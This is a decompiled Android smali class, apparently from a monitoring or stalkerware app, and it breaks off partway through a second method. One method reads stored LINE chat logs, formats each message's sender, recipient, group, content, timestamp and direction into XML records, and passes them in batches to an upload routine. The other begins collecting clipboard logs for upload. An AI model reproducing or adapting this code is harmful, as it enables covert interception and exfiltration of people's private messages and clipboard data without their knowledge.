.class public Lw/f;
.super Ljava/lang/Object;
.source "SourceFile"


# static fields
.field public static a:Ljava/lang/String; = ""

.field public static b:Ljava/lang/String; = ""

.field public static c:Ljava/lang/String; = ""

.field public static d:Ljava/lang/String; = ""

.field public static e:Z = false

.field private static f:Ljava/lang/String; = "-1"

.field private static volatile g:Z = false

.field private static h:Ljava/lang/String; = ""

.field public static i:Z = false

.field public static volatile j:Ljava/util/List;

.field public static volatile k:Ljava/util/List;

.field public static volatile l:Ljava/util/List;

.field public static volatile m:Ljava/util/concurrent/ConcurrentHashMap;

.field public static n:Z

.field public static o:Ljava/lang/String;


# direct methods
.method static constructor <clinit>()V
    .locals 1

    .line 1
    new-instance v0, Ljava/util/concurrent/CopyOnWriteArrayList;

    .line 2
    .line 3
    invoke-direct {v0}, Ljava/util/concurrent/CopyOnWriteArrayList;-><init>()V

    .line 4
    .line 5
    .line 6
    sput-object v0, Lw/f;->j:Ljava/util/List;

    .line 7
    .line 8
    new-instance v0, Ljava/util/concurrent/CopyOnWriteArrayList;

    .line 9
    .line 10
    invoke-direct {v0}, Ljava/util/concurrent/CopyOnWriteArrayList;-><init>()V

    .line 11
    .line 12
    .line 13
    sput-object v0, Lw/f;->k:Ljava/util/List;

    .line 14
    .line 15
    new-instance v0, Ljava/util/concurrent/CopyOnWriteArrayList;

    .line 16
    .line 17
    invoke-direct {v0}, Ljava/util/concurrent/CopyOnWriteArrayList;-><init>()V

    .line 18
    .line 19
    .line 20
    sput-object v0, Lw/f;->l:Ljava/util/List;

    .line 21
    .line 22
    new-instance v0, Ljava/util/concurrent/ConcurrentHashMap;

    .line 23
    .line 24
    invoke-direct {v0}, Ljava/util/concurrent/ConcurrentHashMap;-><init>()V

    .line 25
    .line 26
    .line 27
    sput-object v0, Lw/f;->m:Ljava/util/concurrent/ConcurrentHashMap;

    .line 28
    .line 29
    const/4 v0, 0x0

    .line 30
    sput-boolean v0, Lw/f;->n:Z

    .line 31
    .line 32
    const-string v0, ""

    .line 33
    .line 34
    sput-object v0, Lw/f;->o:Ljava/lang/String;

    .line 35
    .line 36
    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    .line 2
    .line 3
    .line 4
    return-void
.end method

.method public static declared-synchronized A(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 18

    .line 1
    move-object/from16 v0, p3

    .line 2
    .line 3
    const-class v7, Lw/f;

    .line 4
    .line 5
    monitor-enter v7

    .line 6
    :try_start_0
    new-instance v8, Ln1/c;

    .line 7
    .line 8
    invoke-direct {v8, v0}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 9
    .line 10
    .line 11
    const-string v1, ""

    .line 12
    .line 13
    invoke-static {}, Ln1/f;->j0()Ljava/lang/String;

    .line 14
    .line 15
    .line 16
    move-result-object v2

    .line 17
    const-string v3, "linelogs"

    .line 18
    .line 19
    const-string v4, ""

    .line 20
    .line 21
    invoke-virtual {v8, v3, v2, v4}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 22
    .line 23
    .line 24
    move-result-object v9

    .line 25
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 26
    .line 27
    .line 28
    move-result v10

    .line 29
    const-string v3, ""

    .line 30
    .line 31
    const/4 v11, 0x0

    .line 32
    move-object v12, v2

    .line 33
    move-object v13, v3

    .line 34
    const/4 v14, 0x0

    .line 35
    move-object v3, v1

    .line 36
    :goto_0
    if-ge v14, v10, :cond_f

    .line 37
    .line 38
    invoke-virtual {v9, v14}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 39
    .line 40
    .line 41
    move-result-object v1

    .line 42
    move-object v15, v1

    .line 43
    check-cast v15, Lj1/u;

    .line 44
    .line 45
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 46
    .line 47
    const-string v2, "-1"

    .line 48
    .line 49
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 50
    .line 51
    .line 52
    move-result v1

    .line 53
    if-eqz v1, :cond_0

    .line 54
    .line 55
    goto/16 :goto_5

    .line 56
    .line 57
    :cond_0
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 58
    .line 59
    const-string v2, "1"

    .line 60
    .line 61
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 62
    .line 63
    .line 64
    move-result v1

    .line 65
    if-nez v1, :cond_2

    .line 66
    .line 67
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 68
    .line 69
    .line 70
    move-result v1

    .line 71
    if-lez v1, :cond_2

    .line 72
    .line 73
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 74
    .line 75
    new-instance v1, Ljava/lang/StringBuilder;

    .line 76
    .line 77
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 78
    .line 79
    .line 80
    const-string v2, " line "

    .line 81
    .line 82
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 83
    .line 84
    .line 85
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 86
    .line 87
    .line 88
    const-string v2, "\nvoice"

    .line 89
    .line 90
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 91
    .line 92
    .line 93
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 94
    .line 95
    .line 96
    move-result-object v5

    .line 97
    const-string v6, "1"

    .line 98
    .line 99
    move-object/from16 v1, p3

    .line 100
    .line 101
    move-object/from16 v2, p2

    .line 102
    .line 103
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 104
    .line 105
    .line 106
    move-result v1

    .line 107
    sput-boolean v1, Lw/f;->g:Z

    .line 108
    .line 109
    const-string v3, ""

    .line 110
    .line 111
    sget-boolean v1, Lw/f;->g:Z

    .line 112
    .line 113
    if-eqz v1, :cond_1

    .line 114
    .line 115
    goto :goto_1

    .line 116
    :cond_1
    sput-boolean v11, Lw/f;->g:Z

    .line 117
    .line 118
    goto/16 :goto_6

    .line 119
    .line 120
    :catchall_0
    move-exception v0

    .line 121
    goto/16 :goto_7

    .line 122
    .line 123
    :cond_2
    :goto_1
    new-instance v1, Ljava/lang/StringBuilder;

    .line 124
    .line 125
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 126
    .line 127
    .line 128
    const-string v2, "<Conversation><GroupChat>"

    .line 129
    .line 130
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 131
    .line 132
    .line 133
    iget-object v2, v15, Lj1/u;->n:Ljava/lang/String;

    .line 134
    .line 135
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 136
    .line 137
    .line 138
    move-result-object v2

    .line 139
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 140
    .line 141
    .line 142
    const-string v2, "</GroupChat><Sender>"

    .line 143
    .line 144
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 145
    .line 146
    .line 147
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 148
    .line 149
    .line 150
    move-result-object v1

    .line 151
    new-instance v2, Ljava/lang/StringBuilder;

    .line 152
    .line 153
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 154
    .line 155
    .line 156
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 157
    .line 158
    .line 159
    iget-object v1, v15, Lj1/u;->b:Ljava/lang/String;

    .line 160
    .line 161
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 162
    .line 163
    .line 164
    move-result-object v1

    .line 165
    invoke-static {v1}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 166
    .line 167
    .line 168
    move-result-object v1

    .line 169
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 170
    .line 171
    .line 172
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 173
    .line 174
    .line 175
    move-result-object v1

    .line 176
    new-instance v2, Ljava/lang/StringBuilder;

    .line 177
    .line 178
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 179
    .line 180
    .line 181
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 182
    .line 183
    .line 184
    const-string v1, "</Sender><Recipient>"

    .line 185
    .line 186
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 187
    .line 188
    .line 189
    iget-object v1, v15, Lj1/u;->k:Ljava/lang/String;

    .line 190
    .line 191
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 192
    .line 193
    .line 194
    move-result-object v1

    .line 195
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 196
    .line 197
    .line 198
    const-string v1, "</Recipient><Content>"

    .line 199
    .line 200
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 201
    .line 202
    .line 203
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 204
    .line 205
    .line 206
    move-result-object v1

    .line 207
    iget-object v2, v15, Lj1/u;->m:Ljava/lang/String;

    .line 208
    .line 209
    const-string v4, "1"

    .line 210
    .line 211
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 212
    .line 213
    .line 214
    move-result v2

    .line 215
    if-nez v2, :cond_4

    .line 216
    .line 217
    iget-object v13, v15, Lj1/u;->c:Ljava/lang/String;

    .line 218
    .line 219
    invoke-static {v0, v13}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 220
    .line 221
    .line 222
    move-result-object v2

    .line 223
    if-nez v2, :cond_3

    .line 224
    .line 225
    goto/16 :goto_5

    .line 226
    .line 227
    :cond_3
    new-instance v4, Ljava/lang/StringBuilder;

    .line 228
    .line 229
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 230
    .line 231
    .line 232
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 233
    .line 234
    .line 235
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 236
    .line 237
    .line 238
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 239
    .line 240
    .line 241
    move-result-object v1

    .line 242
    goto :goto_2

    .line 243
    :cond_4
    new-instance v2, Ljava/lang/StringBuilder;

    .line 244
    .line 245
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 246
    .line 247
    .line 248
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 249
    .line 250
    .line 251
    iget-object v1, v15, Lj1/u;->c:Ljava/lang/String;

    .line 252
    .line 253
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 254
    .line 255
    .line 256
    move-result-object v1

    .line 257
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 258
    .line 259
    .line 260
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 261
    .line 262
    .line 263
    move-result-object v1

    .line 264
    :goto_2
    new-instance v2, Ljava/lang/StringBuilder;

    .line 265
    .line 266
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 267
    .line 268
    .line 269
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 270
    .line 271
    .line 272
    const-string v1, "</Content><TimeStamp>"

    .line 273
    .line 274
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 275
    .line 276
    .line 277
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 278
    .line 279
    .line 280
    move-result-object v1

    .line 281
    iget-object v2, v15, Lj1/u;->d:Ljava/lang/String;

    .line 282
    .line 283
    const-string v4, ""

    .line 284
    .line 285
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 286
    .line 287
    .line 288
    move-result v2

    .line 289
    if-eqz v2, :cond_5

    .line 290
    .line 291
    goto :goto_3

    .line 292
    :cond_5
    iget-object v12, v15, Lj1/u;->d:Ljava/lang/String;

    .line 293
    .line 294
    invoke-virtual {v12}, Ljava/lang/String;->length()I

    .line 295
    .line 296
    .line 297
    move-result v2

    .line 298
    const/16 v4, 0xd

    .line 299
    .line 300
    if-ne v2, v4, :cond_6

    .line 301
    .line 302
    new-instance v2, Ljava/lang/StringBuilder;

    .line 303
    .line 304
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 305
    .line 306
    .line 307
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 308
    .line 309
    .line 310
    const-string v1, ""

    .line 311
    .line 312
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 313
    .line 314
    .line 315
    iget-object v1, v15, Lj1/u;->d:Ljava/lang/String;

    .line 316
    .line 317
    invoke-static {v1}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 318
    .line 319
    .line 320
    move-result-wide v4

    .line 321
    long-to-double v4, v4

    .line 322
    const-wide v16, 0x3f50624dd2f1a9fcL    # 0.001

    .line 323
    .line 324
    .line 325
    .line 326
    .line 327
    mul-double v4, v4, v16

    .line 328
    .line 329
    double-to-long v4, v4

    .line 330
    invoke-virtual {v2, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 331
    .line 332
    .line 333
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 334
    .line 335
    .line 336
    move-result-object v1

    .line 337
    goto :goto_3

    .line 338
    :cond_6
    new-instance v2, Ljava/lang/StringBuilder;

    .line 339
    .line 340
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 341
    .line 342
    .line 343
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 344
    .line 345
    .line 346
    iget-object v1, v15, Lj1/u;->d:Ljava/lang/String;

    .line 347
    .line 348
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 349
    .line 350
    .line 351
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 352
    .line 353
    .line 354
    move-result-object v1

    .line 355
    :goto_3
    new-instance v2, Ljava/lang/StringBuilder;

    .line 356
    .line 357
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 358
    .line 359
    .line 360
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 361
    .line 362
    .line 363
    const-string v1, "</TimeStamp><Flag>"

    .line 364
    .line 365
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 366
    .line 367
    .line 368
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 369
    .line 370
    .line 371
    move-result-object v1

    .line 372
    new-instance v2, Ljava/lang/StringBuilder;

    .line 373
    .line 374
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 375
    .line 376
    .line 377
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 378
    .line 379
    .line 380
    iget-object v1, v15, Lj1/u;->a:Ljava/lang/String;

    .line 381
    .line 382
    const-string v4, "Incoming"

    .line 383
    .line 384
    invoke-virtual {v1, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 385
    .line 386
    .line 387
    move-result v1

    .line 388
    xor-int/lit8 v1, v1, 0x1

    .line 389
    .line 390
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 391
    .line 392
    .line 393
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 394
    .line 395
    .line 396
    move-result-object v1

    .line 397
    new-instance v2, Ljava/lang/StringBuilder;

    .line 398
    .line 399
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 400
    .line 401
    .line 402
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 403
    .line 404
    .line 405
    const-string v1, "</Flag><AppName>18</AppName><log_type>1</log_type></Conversation>"

    .line 406
    .line 407
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 408
    .line 409
    .line 410
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 411
    .line 412
    .line 413
    move-result-object v1

    .line 414
    new-instance v2, Ljava/lang/StringBuilder;

    .line 415
    .line 416
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 417
    .line 418
    .line 419
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 420
    .line 421
    .line 422
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 423
    .line 424
    .line 425
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 426
    .line 427
    .line 428
    move-result-object v3

    .line 429
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 430
    .line 431
    const-string v2, "1"

    .line 432
    .line 433
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 434
    .line 435
    .line 436
    move-result v1

    .line 437
    if-nez v1, :cond_8

    .line 438
    .line 439
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 440
    .line 441
    .line 442
    move-result v1

    .line 443
    if-lez v1, :cond_8

    .line 444
    .line 445
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 446
    .line 447
    new-instance v1, Ljava/lang/StringBuilder;

    .line 448
    .line 449
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 450
    .line 451
    .line 452
    const-string v2, " line "

    .line 453
    .line 454
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 455
    .line 456
    .line 457
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 458
    .line 459
    .line 460
    const-string v2, "\nvoice"

    .line 461
    .line 462
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 463
    .line 464
    .line 465
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 466
    .line 467
    .line 468
    move-result-object v5

    .line 469
    iget-object v6, v15, Lj1/u;->m:Ljava/lang/String;

    .line 470
    .line 471
    move-object/from16 v1, p3

    .line 472
    .line 473
    move-object/from16 v2, p2

    .line 474
    .line 475
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 476
    .line 477
    .line 478
    move-result v1

    .line 479
    sput-boolean v1, Lw/f;->g:Z

    .line 480
    .line 481
    const-string v16, ""

    .line 482
    .line 483
    sget-boolean v1, Lw/f;->g:Z

    .line 484
    .line 485
    if-eqz v1, :cond_7

    .line 486
    .line 487
    const-string v2, "linelogs"

    .line 488
    .line 489
    const-string v3, "RecType"

    .line 490
    .line 491
    sget-object v4, Lw/f;->f:Ljava/lang/String;

    .line 492
    .line 493
    const-string v5, "content"

    .line 494
    .line 495
    move-object v1, v8

    .line 496
    move-object v6, v13

    .line 497
    invoke-virtual/range {v1 .. v6}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 498
    .line 499
    .line 500
    move-object/from16 v3, v16

    .line 501
    .line 502
    goto :goto_4

    .line 503
    :cond_7
    sput-boolean v11, Lw/f;->g:Z

    .line 504
    .line 505
    goto/16 :goto_6

    .line 506
    .line 507
    :cond_8
    :goto_4
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 508
    .line 509
    const-string v2, "1"

    .line 510
    .line 511
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 512
    .line 513
    .line 514
    move-result v1

    .line 515
    if-eqz v1, :cond_e

    .line 516
    .line 517
    if-nez v14, :cond_a

    .line 518
    .line 519
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 520
    .line 521
    new-instance v1, Ljava/lang/StringBuilder;

    .line 522
    .line 523
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 524
    .line 525
    .line 526
    const-string v2, " line "

    .line 527
    .line 528
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 529
    .line 530
    .line 531
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 532
    .line 533
    .line 534
    const-string v2, "\n"

    .line 535
    .line 536
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 537
    .line 538
    .line 539
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 540
    .line 541
    .line 542
    move-result-object v5

    .line 543
    const-string v6, "1"

    .line 544
    .line 545
    move-object/from16 v1, p3

    .line 546
    .line 547
    move-object/from16 v2, p2

    .line 548
    .line 549
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 550
    .line 551
    .line 552
    move-result v1

    .line 553
    sput-boolean v1, Lw/f;->g:Z

    .line 554
    .line 555
    const-string v3, ""

    .line 556
    .line 557
    sget-boolean v1, Lw/f;->g:Z

    .line 558
    .line 559
    if-eqz v1, :cond_9

    .line 560
    .line 561
    goto :goto_5

    .line 562
    :cond_9
    sput-boolean v11, Lw/f;->g:Z

    .line 563
    .line 564
    goto :goto_6

    .line 565
    :cond_a
    sget-boolean v1, Lw/f;->g:Z

    .line 566
    .line 567
    if-eqz v1, :cond_e

    .line 568
    .line 569
    rem-int/lit8 v1, v14, 0x64

    .line 570
    .line 571
    if-nez v1, :cond_b

    .line 572
    .line 573
    if-lt v14, v10, :cond_c

    .line 574
    .line 575
    :cond_b
    add-int/lit8 v1, v10, -0x1

    .line 576
    .line 577
    if-ne v14, v1, :cond_e

    .line 578
    .line 579
    :cond_c
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 580
    .line 581
    new-instance v1, Ljava/lang/StringBuilder;

    .line 582
    .line 583
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 584
    .line 585
    .line 586
    const-string v2, " line "

    .line 587
    .line 588
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 589
    .line 590
    .line 591
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 592
    .line 593
    .line 594
    const-string v2, "\n"

    .line 595
    .line 596
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 597
    .line 598
    .line 599
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 600
    .line 601
    .line 602
    move-result-object v5

    .line 603
    const-string v6, "1"

    .line 604
    .line 605
    move-object/from16 v1, p3

    .line 606
    .line 607
    move-object/from16 v2, p2

    .line 608
    .line 609
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 610
    .line 611
    .line 612
    move-result v1

    .line 613
    sput-boolean v1, Lw/f;->g:Z

    .line 614
    .line 615
    const-string v3, ""

    .line 616
    .line 617
    sget-boolean v1, Lw/f;->g:Z

    .line 618
    .line 619
    if-eqz v1, :cond_d

    .line 620
    .line 621
    goto :goto_5

    .line 622
    :cond_d
    sput-boolean v11, Lw/f;->g:Z

    .line 623
    .line 624
    goto :goto_6

    .line 625
    :cond_e
    :goto_5
    add-int/lit8 v14, v14, 0x1

    .line 626
    .line 627
    goto/16 :goto_0

    .line 628
    .line 629
    :cond_f
    :goto_6
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 630
    .line 631
    .line 632
    move-result v0

    .line 633
    if-lez v0, :cond_10

    .line 634
    .line 635
    sget-boolean v0, Lw/f;->g:Z

    .line 636
    .line 637
    if-eqz v0, :cond_10

    .line 638
    .line 639
    invoke-virtual {v9, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 640
    .line 641
    .line 642
    move-result-object v0

    .line 643
    check-cast v0, Lj1/u;

    .line 644
    .line 645
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 646
    .line 647
    invoke-static {v0}, Ln1/f;->M1(Ljava/lang/String;)V

    .line 648
    .line 649
    .line 650
    :cond_10
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 651
    .line 652
    monitor-exit v7

    .line 653
    return-object v0

    .line 654
    :goto_7
    monitor-exit v7

    .line 655
    throw v0
.end method

.method public static B(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)V
    .locals 11

    .line 1
    invoke-static {p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 2
    .line 3
    .line 4
    move-result p1

    .line 5
    if-nez p1, :cond_0

    .line 6
    .line 7
    return-void

    .line 8
    :cond_0
    invoke-static {}, Lj1/k;->f()Z

    .line 9
    .line 10
    .line 11
    new-instance p1, Ln1/c;

    .line 12
    .line 13
    invoke-direct {p1, p3}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 14
    .line 15
    .line 16
    invoke-static {}, Ln1/g;->k0()Ljava/lang/String;

    .line 17
    .line 18
    .line 19
    move-result-object v0

    .line 20
    const-string v1, "clipboardlogs"

    .line 21
    .line 22
    invoke-virtual {p1, v1, v0}, Ln1/c;->A(Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 23
    .line 24
    .line 25
    move-result-object p1

    .line 26
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 27
    .line 28
    .line 29
    move-result v0

    .line 30
    if-nez v0, :cond_1

    .line 31
    .line 32
    return-void

    .line 33
    :cond_1
    invoke-static {}, Lj1/k;->f()Z

    .line 34
    .line 35
    .line 36
    move-result v0

    .line 37
    if-eqz v0, :cond_2

    .line 38
    .line 39
    new-instance v0, Ljava/lang/StringBuilder;

    .line 40
    .line 41
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 42
    .line 43
    .line 44
    const-string v1, "upload_ClipBoard size:"

    .line 45
    .line 46
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 47
    .line 48
    .line 49
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 50
    .line 51
    .line 52
    move-result v1

    .line 53
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 54
    .line 55
    .line 56
    :cond_2
    const/4 v0, 0x0

    .line 57
    const-string v1, ""

    .line 58
    .line 59
    move-object v3, v1

    .line 60
    const/4 v2, 0x0

    .line 61
    :goto_0
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 62
    .line 63
    .line 64
    move-result v4

    .line 65
    if-ge v2, v4, :cond_3

    .line 66
    .line 67
    invoke-virtual {p1, v2}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 68
    .line 69
